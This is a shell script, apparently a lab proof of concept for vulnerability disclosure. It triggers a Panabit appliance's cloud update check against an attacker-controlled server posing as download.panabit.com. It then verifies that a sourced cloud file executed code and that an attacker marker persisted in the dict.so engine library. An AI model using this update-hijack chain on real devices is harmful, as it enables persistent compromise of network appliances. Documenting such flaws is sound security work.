# B08-25 PoC B3 - lab command executed inside the emulated Panabit guest.
# Vendor entry point used by the web UI "check now" button (ajax_sys_news:114): system_news_check get_dpi_news
. /etc/PG.conf
SNC=/usr/ramdisk/app/webui/bin/system_news_check
CURL=/usr/bin/curl
echo "[DPI info as served by the attacker server]"
${CURL} --connect-timeout 10 -m 20 -s -k https://download.panabit.com:9443/api/DPI_TANGr7p5.info
echo "=== [B3] vendor entry point of the web UI 'check now' button (ajax_sys_news:114) ==="
rm -f /tmp/poc_cloud_info_rce.txt
date '+%T'; ${SNC} get_dpi_news; echo "exit=$?"; date '+%T'
echo "[/usr/ramdisk/upgrade right after the call]"; ls -la /usr/ramdisk/upgrade/ 2>&1; cat /usr/ramdisk/upgrade/attacker_marker.txt 2>&1
echo "[marker written by the sourced cloud file]"; cat /tmp/poc_cloud_info_rce.txt
echo "[system_dpi.info written by the vendor script]"; cat /usr/ramdisk/tmp/sys_new/system_dpi.info
echo "[saved switch state: auto-upgrade is OFF]"; cat ${PGETC}/web/system_dpi_check.conf
sleep 10
echo "[after ipe_monitor handled 'upgrade_sigdb']"; ls -la /usr/ramdisk/upgrade/ 2>&1; cat /usr/ramdisk/tmp/dpiupresult 2>&1
echo "[engine files - vendor md5: dict.so 2120e5c8a14344aa5a4f82533d9105e3, dpi.so 9afca02f8f148da3c19391e495c1836d]"
md5sum /usr/ramdisk/bin/dpi.so /usr/ramdisk/bin/dict.so /usr/panabit/bin/dpi.so /usr/panabit/bin/dict.so
ls -la /usr/panabit/bin/dict.so /usr/ramdisk/bin/dict.so
echo "[attacker marker inside the persistent /usr/panabit/bin/dict.so]"; grep -a 'B08-25 POC' /usr/panabit/bin/dict.so || echo "(marker not found)"
echo "[engine still alive]"; ps -eo pid,user,args | grep '[p]anaos'; /usr/ramdisk/bin/floweye config stat 2>&1 | grep '^cfgload='
